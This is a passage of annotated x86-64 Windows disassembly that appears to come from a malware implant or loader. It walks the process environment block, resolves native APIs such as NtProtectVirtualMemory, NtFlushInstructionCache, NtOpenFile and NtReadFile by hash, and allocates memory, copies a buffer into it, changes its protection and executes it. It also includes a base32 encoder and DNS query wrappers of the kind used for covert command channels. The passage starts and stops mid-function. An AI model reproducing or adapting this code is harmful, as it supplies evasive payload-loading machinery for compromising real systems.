.L2dee:
    call qword ptr [r14 + 0x120]
.L2df5:
    mov r8, qword ptr [rsp + 0x60]
.L2dfa:
    xor edx, edx
.L2dfc:
    mov rax, qword ptr gs:[0x30]
.L2e05:
    mov rax, qword ptr [rax + 0x60]
.L2e09:
    mov rcx, qword ptr [rax + 0x30]
.L2e0d:
    call qword ptr [r14 + 0x120]
.L2e14:
    mov r8, r13
.L2e17:
    xor edx, edx
.L2e19:
    mov rax, qword ptr gs:[0x30]
.L2e22:
    mov rax, qword ptr [rax + 0x60]
.L2e26:
    mov rcx, qword ptr [rax + 0x30]
.L2e2a:
    call qword ptr [r14 + 0x120]
.L2e31:
    mov r8, qword ptr [rsp + 0x58]
.L2e36:
    xor edx, edx
.L2e38:
    mov rax, qword ptr gs:[0x30]
.L2e41:
    mov rax, qword ptr [rax + 0x60]
.L2e45:
    mov rcx, qword ptr [rax + 0x30]
.L2e49:
    call qword ptr [r14 + 0x120]
.L2e50:
    mov eax, dword ptr [r14 + 0xa0]
.L2e57:
    test eax, eax
.L2e59:
    jle short .L2e8c
.L2e5b:
    xor ebx, ebx
.L2e5d:
    .byte 0x0f,0x1f,0x00   /* nop dword ptr [rax] */
.L2e60:
    mov rax, qword ptr gs:[0x30]
.L2e69:
    mov rax, qword ptr [rax + 0x60]
.L2e6d:
    mov r8, qword ptr [r14 + rbx*8 + 0x10]
.L2e72:
    xor edx, edx
.L2e74:
    add rbx, 1
.L2e78:
    mov rcx, qword ptr [rax + 0x30]
.L2e7c:
    call qword ptr [r14 + 0x120]
.L2e83:
    cmp dword ptr [r14 + 0xa0], ebx
.L2e8a:
    jg short .L2e60
.L2e8c:
    mov dword ptr [rsp + 0x30], 4
.L2e94:
    xor r9d, r9d
.L2e97:
    mov rcx, r14
.L2e9a:
    lea rsi, [rsp + 0x88]
.L2ea2:
    mov dword ptr [rsp + 0x28], 0x3000
.L2eaa:
    mov rax, qword ptr [r14 + 0xd0]
.L2eb1:
    lea rbx, [rsp + 0x90]
.L2eb9:
    mov rdx, 0xffffffffffffffff
.L2ec0:
    mov qword ptr [rsp + 0x20], rsi
.L2ec5:
    mov r8, rbx
.L2ec8:
    mov qword ptr [rsp + 0x88], rax
.L2ed0:
    mov qword ptr [rsp + 0x90], 0
.L2edc:
    call .L39e0
.L2ee1:
    test eax, eax
.L2ee3:
    js .L2f6f
.L2ee9:
    mov rcx, qword ptr [rsp + 0x90]
.L2ef1:
    test rcx, rcx
.L2ef4:
    je short .L2f66
.L2ef6:
    mov rdx, qword ptr [r14 + 0xc8]
.L2efd:
    mov r8, qword ptr [r14 + 0xd0]
.L2f04:
    call .L35a0
.L2f09:
    mov r8, qword ptr [r14 + 0xc8]
.L2f10:
    xor edx, edx
.L2f12:
    mov rax, qword ptr gs:[0x30]
.L2f1b:
    mov rax, qword ptr [rax + 0x60]
.L2f1f:
    mov rcx, qword ptr [rax + 0x30]
.L2f23:
    call qword ptr [r14 + 0x120]
.L2f2a:
    mov r9, rsi
.L2f2d:
    mov r8, rbx
.L2f30:
    mov rcx, r14
.L2f33:
    lea rax, [rsp + 0x84]
.L2f3b:
    mov dword ptr [rsp + 0x20], 0x20
.L2f43:
    mov rdx, 0xffffffffffffffff
.L2f4a:
    mov qword ptr [rsp + 0x28], rax
.L2f4f:
    mov dword ptr [rsp + 0x84], 0
.L2f5a:
    call .L3be0
.L2f5f:
    call qword ptr [rsp + 0x90]
.L2f66:
    xor ecx, ecx
.L2f68:
    call qword ptr [r14 + 0x108]
.L2f6f:
    lea rsp, [rbp - 0x38]
.L2f73:
    pop rbx
.L2f74:
    pop rsi
.L2f75:
    pop rdi
.L2f76:
    pop r12
.L2f78:
    pop r13
.L2f7a:
    pop r14
.L2f7c:
    pop r15
.L2f7e:
    pop rbp
.L2f7f:
    ret
.L2f80:
    push rbp
.L2f81:
    xor eax, eax
.L2f83:
    mov rbp, rsp
.L2f86:
    push r13
.L2f88:
    mov r13, rcx
.L2f8b:
    mov ecx, 0x45
.L2f90:
    push r12
.L2f92:
    push rdi
.L2f93:
    push rsi
.L2f94:
    push rbx
.L2f95:
    mov ebx, edx
.L2f97:
    and rsp, 0xfffffffffffffff0
.L2f9b:
    sub rsp, 0x4a0
.L2fa2:
    lea r12, [rsp + 0x270]
.L2faa:
    mov rdi, r12
.L2fad:
    rep stosq
.L2fb0:
    mov rdx, qword ptr gs:[0x60]
.L2fb9:
    movzx eax, byte ptr [rdx + 0xbc]
.L2fc0:
    and eax, 0x70
.L2fc3:
    cmp al, 0x70
.L2fc5:
    je .L31a4
.L2fcb:
    mov r8, qword ptr [rdx + 0x18]
.L2fcf:
    jmp short .L2fdc
.L2fd1:
    .byte 0x0f,0x1f,0x80,0x00,0x00,0x00,0x00   /* nop dword ptr [rax] */
.L2fd8:
    sub r8, 1
.L2fdc:
    cmp word ptr [r8], 0x5a4d   /* literal "MZ" */
.L2fe2:
    jne short .L2fd8
.L2fe4:
    movsxd rax, dword ptr [r8 + 0x3c]
.L2fe8:
    lea rdx, [rax - 0x40]
.L2fec:
    cmp rdx, 0x3bf
.L2ff3:
    ja short .L2fd8
.L2ff5:
    cmp dword ptr [r8 + rax], 0x4550
.L2ffd:
    jne short .L2fd8
.L2fff:
    mov edx, 0x7cd38ecb   /* API hash 0x7cd38ecb -> RtlFreeHeap */
.L3004:
    mov rcx, r12
.L3007:
    lea rdi, [rsp + 0x30]
.L300c:
    mov rsi, r12
.L300f:
    mov qword ptr [rsp + 0x348], r8
.L3017:
    call .L610
.L301c:
    mov r8, qword ptr [rsp + 0x348]
.L3024:
    mov edx, 0x5a6ec33a   /* API hash 0x5a6ec33a -> sprintf */
.L3029:
    mov rcx, r12
.L302c:
    mov qword ptr [rsp + 0x390], rax
.L3034:
    call .L610
.L3039:
    mov r8, qword ptr [rsp + 0x348]
.L3041:
    mov edx, 0xce1f3910   /* API hash 0xce1f3910 -> NtProtectVirtualMemory */
.L3046:
    mov rcx, r12
.L3049:
    mov qword ptr [rsp + 0x370], rax
.L3051:
    call .L610
.L3056:
    mov r8d, 1
.L305c:
    xor edx, edx
.L305e:
    mov rcx, rax
.L3061:
    mov qword ptr [rsp + 0x3a0], rax
.L3069:
    call .Ldd0
.L306e:
    mov rcx, qword ptr [rsp + 0x3a0]
.L3076:
    mov word ptr [rsp + 0x3ea], ax
.L307e:
    call .Laf0
.L3083:
    mov r8, qword ptr [rsp + 0x348]
.L308b:
    mov edx, 0x451b6c4c   /* API hash 0x451b6c4c -> LdrGetDllHandleEx */
.L3090:
    mov rcx, r12
.L3093:
    mov qword ptr [rsp + 0x400], rax
.L309b:
    call .L610
.L30a0:
    mov r8, qword ptr [rsp + 0x348]
.L30a8:
    mov edx, 0x12e6f825   /* API hash 0x12e6f825 -> LdrGetProcedureAddress */
.L30ad:
    mov rcx, r12
.L30b0:
    mov qword ptr [rsp + 0x3b0], rax
.L30b8:
    call .L610
.L30bd:
    mov r8d, 1
.L30c3:
    mov edx, 0xfe6e3d5a   /* module-name hash 0xfe6e3d5a -> kernel32.dll */
.L30c8:
    xor ecx, ecx
.L30ca:
    mov qword ptr [rsp + 0x3a8], rax
.L30d2:
    mov qword ptr [rsp + 0x260], 0
.L30de:
    mov qword ptr [rsp + 0x268], 0
.L30ea:
    call .L7d0
.L30ef:
    mov rcx, rax
.L30f2:
    mov qword ptr [rsp + 0x268], rax
.L30fa:
    call .L3730
.L30ff:
    xor r8d, r8d
.L3102:
    xor edx, edx
.L3104:
    mov ecx, 1
.L3109:
    add eax, eax
.L310b:
    lea r9, [rsp + 0x260]
.L3113:
    mov word ptr [rsp + 0x260], ax
.L311b:
    add eax, 2
.L311e:
    mov word ptr [rsp + 0x262], ax
.L3126:
    lea rax, [rsp + 0x350]
.L312e:
    mov qword ptr [rsp + 0x20], rax
.L3133:
    call qword ptr [rsp + 0x3b0]
.L313a:
    mov edx, 0x6e2a0952   /* API hash 0x6e2a0952 -> NtFlushInstructionCache */
.L313f:
    mov rcx, r12
.L3142:
    mov r8, qword ptr [rsp + 0x348]
.L314a:
    call .L610
.L314f:
    mov r8d, 1
.L3155:
    xor edx, edx
.L3157:
    mov rcx, rax
.L315a:
    mov qword ptr [rsp + 0x3c8], rax
.L3162:
    call .Ldd0
.L3167:
    mov rcx, qword ptr [rsp + 0x3c8]
.L316f:
    mov word ptr [rsp + 0x3f0], ax
.L3177:
    call .Laf0
.L317c:
    mov rcx, r12
.L317f:
    mov qword ptr [rsp + 0x418], rax
.L3187:
    call .L37b0
.L318c:
    mov ecx, 0x45
.L3191:
    mov r8d, ebx
.L3194:
    mov rdx, r13
.L3197:
    rep movsq
.L319a:
    lea rcx, [rsp + 0x30]
.L319f:
    call .L2560
.L31a4:
    lea rsp, [rbp - 0x28]
.L31a8:
    pop rbx
.L31a9:
    pop rsi
.L31aa:
    pop rdi
.L31ab:
    pop r12
.L31ad:
    pop r13
.L31af:
    pop rbp
.L31b0:
    ret
.L31b1:
    nop
.L31b2:
    nop
.L31b3:
    nop
.L31b4:
    nop
.L31b5:
    nop
.L31b6:
    nop
.L31b7:
    nop
.L31b8:
    nop
.L31b9:
    nop
.L31ba:
    nop
.L31bb:
    nop
.L31bc:
    nop
.L31bd:
    nop
.L31be:
    nop
.L31bf:
    nop
.L31c0:
    test rcx, rcx
.L31c3:
    je short .L31f8
.L31c5:
    movsx eax, byte ptr [rcx]
.L31c8:
    xor r8d, r8d
.L31cb:
    sub eax, 0x30
.L31ce:
    cmp eax, 9
.L31d1:
    ja short .L31ef
.L31d3:
    .byte 0x0f,0x1f,0x44,0x00,0x00   /* nop dword ptr [rax + rax] */
.L31d8:
    lea edx, [r8 + r8*4]
.L31dc:
    add rcx, 1
.L31e0:
    lea r8d, [rax + rdx*2]
.L31e4:
    movsx eax, byte ptr [rcx]
.L31e7:
    sub eax, 0x30
.L31ea:
    cmp eax, 9
.L31ed:
    jbe short .L31d8
.L31ef:
    mov eax, r8d
.L31f2:
    ret
.L31f3:
    .byte 0x0f,0x1f,0x44,0x00,0x00   /* nop dword ptr [rax + rax] */
.L31f8:
    xor r8d, r8d
.L31fb:
    mov eax, r8d
.L31fe:
    ret
.L31ff:
    nop
.L3200:
    push r12
.L3202:
    mov r12, rdx
.L3205:
    xor r9d, r9d
.L3208:
    xor edx, edx
.L320a:
    push rdi
.L320b:
    push rsi
.L320c:
    mov rsi, r8
.L320f:
    mov r8d, 1
.L3215:
    push rbx
.L3216:
    mov rbx, rcx
.L3219:
    mov rcx, r12
.L321c:
    sub rsp, 0x58
.L3220:
    mov qword ptr [rsp + 0x30], 0
.L3229:
    lea rdi, [rsp + 0x4c]
.L322e:
    mov qword ptr [rsp + 0x28], 0
.L3237:
    mov qword ptr [rsp + 0x20], rdi
.L323c:
    call qword ptr [rbx + 0x218]
.L3242:
    mov edx, 8
.L3247:
    mov rax, qword ptr gs:[0x30]
.L3250:
    mov rax, qword ptr [rax + 0x60]
.L3254:
    mov rcx, qword ptr [rax + 0x30]
.L3258:
    mov eax, dword ptr [rsp + 0x4c]
.L325c:
    lea r8d, [rax + 1]
.L3260:
    call qword ptr [rbx + 0x110]
.L3266:
    mov qword ptr [rsi], rax
.L3269:
    test rax, rax
.L326c:
    je short .L32e8
.L326e:
    mov rcx, r12
.L3271:
    mov qword ptr [rsp + 0x20], rdi
.L3276:
    mov r9, rax
.L3279:
    xor edx, edx
.L327b:
    mov qword ptr [rsp + 0x30], 0
.L3284:
    mov r8d, 1
.L328a:
    mov qword ptr [rsp + 0x28], 0
.L3293:
    call qword ptr [rbx + 0x218]
.L3299:
    mov r12d, eax
.L329c:
    test eax, eax
.L329e:
    jne short .L32d0
.L32a0:
    mov rax, qword ptr gs:[0x30]
.L32a9:
    mov rax, qword ptr [rax + 0x60]
.L32ad:
    mov r8, qword ptr [rsi]
.L32b0:
    xor edx, edx
.L32b2:
    mov rcx, qword ptr [rax + 0x30]
.L32b6:
    call qword ptr [rbx + 0x120]
.L32bc:
    add rsp, 0x58
.L32c0:
    mov eax, r12d
.L32c3:
    pop rbx
.L32c4:
    pop rsi
.L32c5:
    pop rdi
.L32c6:
    pop r12
.L32c8:
    ret
.L32c9:
    .byte 0x0f,0x1f,0x80,0x00,0x00,0x00,0x00   /* nop dword ptr [rax] */
.L32d0:
    mov r12d, dword ptr [rsp + 0x4c]
.L32d5:
    add rsp, 0x58
.L32d9:
    pop rbx
.L32da:
    pop rsi
.L32db:
    mov eax, r12d
.L32de:
    pop rdi
.L32df:
    pop r12
.L32e1:
    ret
.L32e2:
    .byte 0x66,0x0f,0x1f,0x44,0x00,0x00   /* nop word ptr [rax + rax] */
.L32e8:
    add rsp, 0x58
.L32ec:
    mov r12d, 0x7a
.L32f2:
    pop rbx
.L32f3:
    mov eax, r12d
.L32f6:
    pop rsi
.L32f7:
    pop rdi
.L32f8:
    pop r12
.L32fa:
    ret
.L32fb:
    nop
.L32fc:
    nop
.L32fd:
    nop
.L32fe:
    nop
.L32ff:
    nop
.L3300:
    movabs rax, 0x4847464544434241   /* literal "ABCDEFGH" */
.L330a:
    push rbp
.L330b:
    mov r10, rcx
.L330e:
    mov rbp, rsp
.L3311:
    push r15
.L3313:
    push r14
.L3315:
    mov r14, rdx
.L3318:
    movabs rdx, 0x504f4e4d4c4b4a49   /* literal "IJKLMNOP" */
.L3322:
    push r13
.L3324:
    push r12
.L3326:
    mov r12, r9
.L3329:
    push rdi
.L332a:
    push rsi
.L332b:
    movsxd rsi, r8d
.L332e:
    push rbx
.L332f:
    lea r8d, [rsi + rsi]
.L3333:
    movsxd r8, r8d
.L3336:
    and rsp, 0xfffffffffffffff0
.L333a:
    sub rsp, 0x60
.L333e:
    mov qword ptr [rsp + 0x30], rax
.L3343:
    movabs rax, 0x5857565554535251   /* literal "QRSTUVWX" */
.L334d:
    mov qword ptr [rsp + 0x38], rdx
.L3352:
    movabs rdx, 0x3736353433325a59   /* literal "YZ234567" */
.L335c:
    mov qword ptr [rsp + 0x48], rdx
.L3361:
    mov edx, 8
.L3366:
    mov qword ptr [rsp + 0x40], rax
.L336b:
    mov byte ptr [rsp + 0x50], 0
.L3370:
    mov rax, qword ptr gs:[0x30]
.L3379:
    mov rax, qword ptr [rax + 0x60]
.L337d:
    mov rcx, qword ptr [rax + 0x30]
.L3381:
    call qword ptr [r10 + 0x110]
.L3388:
    mov qword ptr [rsp + 0x28], rsi
.L338d:
    mov qword ptr [r12], rax
.L3391:
    test rsi, rsi
.L3394:
    je .L34a3
.L339a:
    xor edi, edi
.L339c:
    xor esi, esi
.L339e:
    mov r15d, 3
.L33a4:
    .byte 0x0f,0x1f,0x40,0x00   /* nop dword ptr [rax] */
.L33a8:
    mov rbx, qword ptr [rsp + 0x28]
.L33ad:
    mov edx, 5
.L33b2:
    mov dword ptr [rsp + 0x24], edi
.L33b6:
    mov dword ptr [rsp + 0x20], edi
.L33ba:
    sub rbx, rsi
.L33bd:
    cmp rbx, 5
.L33c1:
    cmova rbx, rdx
.L33c5:
    xor edx, edx
.L33c7:
    lea r13d, [rbx - 1]
.L33cb:
    jmp short .L33f9
.L33cd:
    .byte 0x0f,0x1f,0x00   /* nop dword ptr [rax] */
.L33d0:
    mov ecx, r10d
.L33d3:
    sar r8d, cl
.L33d6:
    mov ecx, r8d
.L33d9:
    and ecx, 0x1f
.L33dc:
    add rax, rdi
.L33df:
    movzx ecx, byte ptr [rsp + rcx + 0x30]
.L33e4:
    mov byte ptr [rax + rdx], cl
.L33e7:
    add rdx, 1
.L33eb:
    cmp rdx, 8
.L33ef:
    je .L3484
.L33f5:
    mov rax, qword ptr [r12]
.L33f9:
    lea ecx, [rdx + rdx*4]
.L33fc:
    mov r10d, r15d
.L33ff:
    mov r8d, edx
.L3402:
    mov r11d, ecx
.L3405:
    and ecx, 7
.L3408:
    sar r11d, 3
.L340c:
    sub r10d, ecx
.L340f:
    cmp ebx, r11d
.L3412:
    jle short .L3450
.L3414:
    movsxd r9, r11d
.L3417:
    add r9, rsi
.L341a:
    movzx r8d, byte ptr [r14 + r9]
.L341f:
    test r10d, r10d
.L3422:
    jg short .L33d0
.L3424:
    sub ecx, 3
.L3427:
    shl r8d, cl
.L342a:
    mov ecx, r8d
.L342d:
    test r10d, r10d
.L3430:
    je short .L33d9
.L3432:
    cmp r13d, r11d
.L3435:
    jle short .L33d9
.L3437:
    movzx r9d, byte ptr [r14 + r9 + 1]
.L343d:
    lea ecx, [r10 + 8]
.L3441:
    sar r9d, cl
.L3444:
    mov ecx, r9d
.L3447:
    or ecx, r8d
.L344a:
    jmp short .L33d9
.L344c:
    .byte 0x0f,0x1f,0x40,0x00   /* nop dword ptr [rax] */
.L3450:
    mov ecx, dword ptr [rsp + 0x20]
.L3454:
    add ecx, edx
.L3456:
    mov edx, 8
.L345b:
    sub edx, r8d
.L345e:
    movsxd rcx, ecx
.L3461:
    lea r8d, [rdx - 1]
.L3465:
    lea rdx, [rcx + 1]
.L3469:
    add r8, rdx
.L346c:
    jmp short .L3478
.L346e:
    .byte 0x66,0x90   /* nop */
.L3470:
    mov rax, qword ptr [r12]
.L3474:
    add rdx, 1
.L3478:
    mov byte ptr [rax + rcx], 0x3d
.L347c:
    mov rcx, rdx
.L347f:
    cmp r8, rdx
.L3482:
    jne short .L3470
.L3484:
    mov eax, dword ptr [rsp + 0x24]
.L3488:
    add rsi, 5
.L348c:
    add rdi, 8
.L3490:
    add eax, 8
.L3493:
    cmp qword ptr [rsp + 0x28], rsi
.L3498:
    jbe short .L34a5
.L349a:
    mov rax, qword ptr [r12]
.L349e:
    jmp .L33a8
.L34a3:
    xor eax, eax
.L34a5:
    lea rsp, [rbp - 0x38]
.L34a9:
    pop rbx
.L34aa:
    pop rsi
.L34ab:
    pop rdi
.L34ac:
    pop r12
.L34ae:
    pop r13
.L34b0:
    pop r14
.L34b2:
    pop r15
.L34b4:
    pop rbp
.L34b5:
    ret
.L34b6:
    nop
.L34b7:
    nop
.L34b8:
    nop
.L34b9:
    nop
.L34ba:
    nop
.L34bb:
    nop
.L34bc:
    nop
.L34bd:
    nop
.L34be:
    nop
.L34bf:
    nop
.L34c0:
    push r13
.L34c2:
    mov r13d, r8d
.L34c5:
    mov r8d, 0x40000001
.L34cb:
    push r12
.L34cd:
    mov r12, rdx
.L34d0:
    mov edx, r13d
.L34d3:
    push rdi
.L34d4:
    push rsi
.L34d5:
    mov rsi, r9
.L34d8:
    xor r9d, r9d
.L34db:
    push rbx
.L34dc:
    mov rbx, rcx
.L34df:
    mov rcx, r12
.L34e2:
    sub rsp, 0x40
.L34e6:
    lea rdi, [rsp + 0x3c]
.L34eb:
    mov qword ptr [rsp + 0x20], rdi
.L34f0:
    call qword ptr [rbx + 0x220]
.L34f6:
    mov edx, 8
.L34fb:
    mov rax, qword ptr gs:[0x30]
.L3504:
    mov rax, qword ptr [rax + 0x60]
.L3508:
    mov rcx, qword ptr [rax + 0x30]
.L350c:
    mov eax, dword ptr [rsp + 0x3c]
.L3510:
    lea r8d, [rax + 1]
.L3514:
    call qword ptr [rbx + 0x110]
.L351a:
    mov qword ptr [rsi], rax
.L351d:
    test rax, rax
.L3520:
    je short .L3588
.L3522:
    mov rcx, r12
.L3525:
    mov qword ptr [rsp + 0x20], rdi
.L352a:
    mov r9, rax
.L352d:
    mov edx, r13d
.L3530:
    mov r8d, 0x40000001
.L3536:
    call qword ptr [rbx + 0x220]
.L353c:
    mov r12d, eax
.L353f:
    test eax, eax
.L3541:
    jne short .L3570
.L3543:
    mov rax, qword ptr gs:[0x30]
.L354c:
    mov rax, qword ptr [rax + 0x60]
.L3550:
    mov r8, qword ptr [rsi]
.L3553:
    xor edx, edx
.L3555:
    mov rcx, qword ptr [rax + 0x30]
.L3559:
    call qword ptr [rbx + 0x120]
.L355f:
    add rsp, 0x40
.L3563:
    mov eax, r12d
.L3566:
    pop rbx
.L3567:
    pop rsi
.L3568:
    pop rdi
.L3569:
    pop r12
.L356b:
    pop r13
.L356d:
    ret
.L356e:
    .byte 0x66,0x90   /* nop */
.L3570:
    add rsp, 0x40
.L3574:
    mov r12d, 1
.L357a:
    pop rbx
.L357b:
    mov eax, r12d
.L357e:
    pop rsi
.L357f:
    pop rdi
.L3580:
    pop r12
.L3582:
    pop r13
.L3584:
    ret
.L3585:
    .byte 0x0f,0x1f,0x00   /* nop dword ptr [rax] */
.L3588:
    add rsp, 0x40
.L358c:
    mov r12d, 0x7a
.L3592:
    pop rbx
.L3593:
    mov eax, r12d
.L3596:
    pop rsi
.L3597:
    pop rdi
.L3598:
    pop r12
.L359a:
    pop r13
.L359c:
    ret
.L359d:
    nop
.L359e:
    nop
.L359f:
    nop
.L35a0:
    test rcx, rcx
.L35a3:
    je short .L35d0
.L35a5:
    test rdx, rdx
.L35a8:
    je short .L35d0
.L35aa:
    xor r9d, r9d
.L35ad:
    test r8, r8
.L35b0:
    je short .L35ca
.L35b2:
    .byte 0x66,0x0f,0x1f,0x44,0x00,0x00   /* nop word ptr [rax + rax] */
.L35b8:
    movzx eax, byte ptr [rdx + r9]
.L35bd:
    mov byte ptr [rcx + r9], al
.L35c1:
    add r9, 1
.L35c5:
    cmp r8, r9
.L35c8:
    jne short .L35b8
.L35ca:
    mov rax, rcx
.L35cd:
    ret
.L35ce:
    .byte 0x66,0x90   /* nop */
.L35d0:
    xor eax, eax
.L35d2:
    ret
.L35d3:
    nop
.L35d4:
    nop
.L35d5:
    nop
.L35d6:
    nop
.L35d7:
    nop
.L35d8:
    nop
.L35d9:
    nop
.L35da:
    nop
.L35db:
    nop
.L35dc:
    nop
.L35dd:
    nop
.L35de:
    nop
.L35df:
    nop
.L35e0:
    test rcx, rcx
.L35e3:
    je short .L3638
.L35e5:
    test rdx, rdx
.L35e8:
    je short .L3638
.L35ea:
    mov r8, rcx
.L35ed:
    sub rsp, 0x28
.L35f1:
    mov rcx, rdx
.L35f4:
    call .L36a0
.L35f9:
    mov rcx, r8
.L35fc:
    mov r9, rax
.L35ff:
    call .L36a0
.L3604:
    add rax, r8
.L3607:
    test r9, r9
.L360a:
    je short .L362d
.L360c:
    xor ecx, ecx
.L360e:
    .byte 0x66,0x90   /* nop */
.L3610:
    movzx r10d, byte ptr [rdx + rcx]
.L3615:
    mov byte ptr [rax + rcx], r10b
.L3619:
    add rcx, 1
.L361d:
    cmp r9, rcx
.L3620:
    jne short .L3610
.L3622:
    mov rcx, r8
.L3625:
    call .L36a0
.L362a:
    add rax, r8
.L362d:
    mov byte ptr [rax], 0
.L3630:
    add rsp, 0x28
.L3634:
    ret
.L3635:
    .byte 0x0f,0x1f,0x00   /* nop dword ptr [rax] */
.L3638:
    ret
.L3639:
    nop
.L363a:
    nop
.L363b:
    nop
.L363c:
    nop
.L363d:
    nop
.L363e:
    nop
.L363f:
    nop
.L3640:
    test rcx, rcx
.L3643:
    je short .L3678
.L3645:
    test rdx, rdx
.L3648:
    je short .L3678
.L364a:
    xor eax, eax
.L364c:
    jmp short .L3659
.L364e:
    .byte 0x66,0x90   /* nop */
.L3650:
    add rax, 1
.L3654:
    cmp r8b, r9b
.L3657:
    jne short .L3670
.L3659:
    movzx r8d, byte ptr [rcx + rax]
.L365e:
    movzx r9d, byte ptr [rdx + rax]
.L3663:
    test r8b, r8b
.L3666:
    jne short .L3650
.L3668:
    movzx eax, r9b
.L366c:
    neg eax
.L366e:
    ret
.L366f:
    nop
.L3670:
    movzx eax, r8b
.L3674:
    sub eax, r9d
.L3677:
    ret
.L3678:
    mov eax, 0xffffffff
.L367d:
    ret
.L367e:
    nop
.L367f:
    nop
.L3680:
    test rcx, rcx
.L3683:
    je short .L3690
.L3685:
    .byte 0xe9,0x16,0x00,0x00,0x00   /* jmp 0x36a0 */
.L368a:
    .byte 0x66,0x0f,0x1f,0x44,0x00,0x00   /* nop word ptr [rax + rax] */
.L3690:
    xor eax, eax
.L3692:
    ret
.L3693:
    nop
.L3694:
    nop
.L3695:
    nop
.L3696:
    nop
.L3697:
    nop
.L3698:
    nop
.L3699:
    nop
.L369a:
    nop
.L369b:
    nop
.L369c:
    nop
.L369d:
    nop
.L369e:
    nop
.L369f:
    nop
.L36a0:
    xor eax, eax
.L36a2:
    cmp byte ptr [rcx], 0
.L36a5:
    je short .L36c0
.L36a7:
    .byte 0x66,0x0f,0x1f,0x84,0x00,0x00,0x00,0x00,0x00   /* nop word ptr [rax + rax] */
.L36b0:
    add rax, 1
.L36b4:
    cmp byte ptr [rcx + rax], 0
.L36b8:
    jne short .L36b0
.L36ba:
    ret
.L36bb:
    .byte 0x0f,0x1f,0x44,0x00,0x00   /* nop dword ptr [rax + rax] */
.L36c0:
    ret
.L36c1:
    nop
.L36c2:
    nop
.L36c3:
    nop
.L36c4:
    nop
.L36c5:
    nop
.L36c6:
    nop
.L36c7:
    nop
.L36c8:
    nop
.L36c9:
    nop
.L36ca:
    nop
.L36cb:
    nop
.L36cc:
    nop
.L36cd:
    nop
.L36ce:
    nop
.L36cf:
    nop
.L36d0:
    test rcx, rcx
.L36d3:
    je short .L3720
.L36d5:
    test rdx, rdx
.L36d8:
    je short .L3720
.L36da:
    movzx r9d, byte ptr [rdx]
.L36de:
    mov rax, rcx
.L36e1:
    test r9b, r9b
.L36e4:
    jne short .L36f4
.L36e6:
    jmp short .L371f
.L36e8:
    .byte 0x0f,0x1f,0x84,0x00,0x00,0x00,0x00,0x00   /* nop dword ptr [rax + rax] */
.L36f0:
    add rcx, 1
.L36f4:
    movzx eax, byte ptr [rcx]
.L36f7:
    test al, al
.L36f9:
    je short .L3720
.L36fb:
    cmp r9b, al
.L36fe:
    jne short .L36f0
.L3700:
    mov r8d, r9d
.L3703:
    xor eax, eax
.L3705:
    .byte 0x0f,0x1f,0x00   /* nop dword ptr [rax] */
.L3708:
    cmp byte ptr [rcx + rax], r8b
.L370c:
    jne short .L36f0
.L370e:
    add rax, 1
.L3712:
    movzx r8d, byte ptr [rdx + rax]
.L3717:
    test r8b, r8b
.L371a:
    jne short .L3708
.L371c:
    mov rax, rcx
.L371f:
    ret
.L3720:
    xor eax, eax
.L3722:
    ret
.L3723:
    nop
.L3724:
    nop
.L3725:
    nop
.L3726:
    nop
.L3727:
    nop
.L3728:
    nop
.L3729:
    nop
.L372a:
    nop
.L372b:
    nop
.L372c:
    nop
.L372d:
    nop
.L372e:
    nop
.L372f:
    nop
.L3730:
    test rcx, rcx
.L3733:
    je short .L3740
.L3735:
    .byte 0xe9,0x16,0x00,0x00,0x00   /* jmp 0x3750 */
.L373a:
    .byte 0x66,0x0f,0x1f,0x44,0x00,0x00   /* nop word ptr [rax + rax] */
.L3740:
    xor eax, eax
.L3742:
    ret
.L3743:
    nop
.L3744:
    nop
.L3745:
    nop
.L3746:
    nop
.L3747:
    nop
.L3748:
    nop
.L3749:
    nop
.L374a:
    nop
.L374b:
    nop
.L374c:
    nop
.L374d:
    nop
.L374e:
    nop
.L374f:
    nop
.L3750:
    cmp word ptr [rcx], 0
.L3754:
    je short .L379f
.L3756:
    xor eax, eax
.L3758:
    jmp short .L3783
.L375a:
    .byte 0x66,0x0f,0x1f,0x44,0x00,0x00   /* nop word ptr [rax + rax] */
.L3760:
    cmp word ptr [rcx + rax*2 + 4], 0
.L3766:
    lea r8, [rax + 2]
.L376a:
    je short .L378f
.L376c:
    cmp word ptr [rcx + rax*2 + 6], 0
.L3772:
    lea r8, [rax + 3]
.L3776:
    je short .L378f
.L3778:
    add rax, 4
.L377c:
    cmp word ptr [rcx + rax*2], 0
.L3781:
    je short .L3798
.L3783:
    cmp word ptr [rcx + rax*2 + 2], 0
.L3789:
    lea r8, [rax + 1]
.L378d:
    jne short .L3760
.L378f:
    mov rax, r8
.L3792:
    ret
.L3793:
    .byte 0x0f,0x1f,0x44,0x00,0x00   /* nop dword ptr [rax + rax] */
.L3798:
    mov r8, rax
.L379b:
    mov rax, r8
.L379e:
    ret
.L379f:
    xor r8d, r8d
.L37a2:
    jmp short .L378f
.L37a4:
    nop
.L37a5:
    nop
.L37a6:
    nop
.L37a7:
    nop
.L37a8:
    nop
.L37a9:
    nop
.L37aa:
    nop
.L37ab:
    nop
.L37ac:
    nop
.L37ad:
    nop
.L37ae:
    nop
.L37af:
    nop
.L37b0:
    push rbp
.L37b1:
    mov edx, 0x7718dab0   /* API hash 0x7718dab0 -> NtOpenFile */
.L37b6:
    mov rbp, rsp
.L37b9:
    push rbx
.L37ba:
    mov rbx, rcx
.L37bd:
    and rsp, 0xfffffffffffffff0
.L37c1:
    sub rsp, 0x40
.L37c5:
    mov r8, qword ptr [rcx + 0xd8]
.L37cc:
    call .L610
.L37d1:
    mov r8d, 1
.L37d7:
    xor edx, edx
.L37d9:
    mov qword ptr [rbx + 0x148], rax
.L37e0:
    mov rcx, rax
.L37e3:
    call .Ldd0
.L37e8:
    mov rcx, qword ptr [rbx + 0x148]
.L37ef:
    mov word ptr [rbx + 0x17c], ax
.L37f6:
    call .Laf0
.L37fb:
    mov r8, qword ptr [rbx + 0xd8]
.L3802:
    mov edx, 0xedc557cd   /* API hash 0xedc557cd -> NtReadFile */
.L3807:
    mov rcx, rbx
.L380a:
    mov qword ptr [rbx + 0x198], rax
.L3811:
    call .L610
.L3816:
    mov r8d, 1
.L381c:
    xor edx, edx
.L381e:
    mov qword ptr [rbx + 0x150], rax
.L3825:
    mov rcx, rax
.L3828:
    call .Ldd0
.L382d:
    mov rcx, qword ptr [rbx + 0x150]
.L3834:
    mov word ptr [rbx + 0x17e], ax
.L383b:
    call .Laf0
.L3840:
    mov r8d, 1
.L3846:
    mov edx, 0xcff37e2f   /* module-name hash 0xcff37e2f -> kernelbase.dll */
.L384b:
    xor ecx, ecx
.L384d:
    mov qword ptr [rbx + 0x1a0], rax
.L3854:
    mov qword ptr [rsp + 0x30], 0
.L385d:
